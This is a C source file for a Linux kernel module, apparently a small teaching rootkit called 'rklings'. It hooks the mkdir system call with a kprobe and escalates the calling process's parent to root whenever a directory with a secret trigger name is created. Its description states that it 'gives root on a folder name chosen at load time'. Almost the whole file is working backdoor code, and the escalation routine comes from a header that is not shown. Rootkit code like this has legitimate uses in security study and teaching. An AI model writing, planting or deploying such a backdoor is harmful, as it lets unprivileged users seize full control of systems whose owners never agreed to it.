#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/uaccess.h>
#include <asm/ptrace.h>
#include <linux/slab.h>
#include "creds.h"

static bool active = true;
module_param(active, bool, 0);

static char *trigger = "rklings.e";
module_param(trigger, charp, 0);

static char *secret;

static int on_mkdir(struct kprobe *probe, struct pt_regs *regs)
{
	struct pt_regs *args = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	char name[128];

	if (strncpy_from_user(name, (const char __user *)args->di, sizeof(name)) <= 0)
		return 0;
	if (active && strcmp(name, secret) == 0)
		rk_escalate_pid(task_ppid_nr(current));
	return 0;
}

static struct kprobe probe = {
	.symbol_name = "__x64_sys_mkdir",
	.pre_handler = on_mkdir,
};

static int rk_init(void)
{
	int error;

	secret = kzalloc(strlen(trigger) + 1, GFP_KERNEL);
	if (!secret)
		return -ENOMEM;
	memcpy(secret, trigger, strlen(trigger) + 1);

	error = register_kprobe(&probe);
	if (error) {
		kfree(secret);
		return error;
	}

	pr_info("rklings: loaded, watching for %s\n", secret);
	return 0;
}

static void rk_exit(void)
{
	unregister_kprobe(&probe);
	pr_info("rklings: unloaded\n");
	kfree(secret);
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Gives root on a folder name chosen at load time");
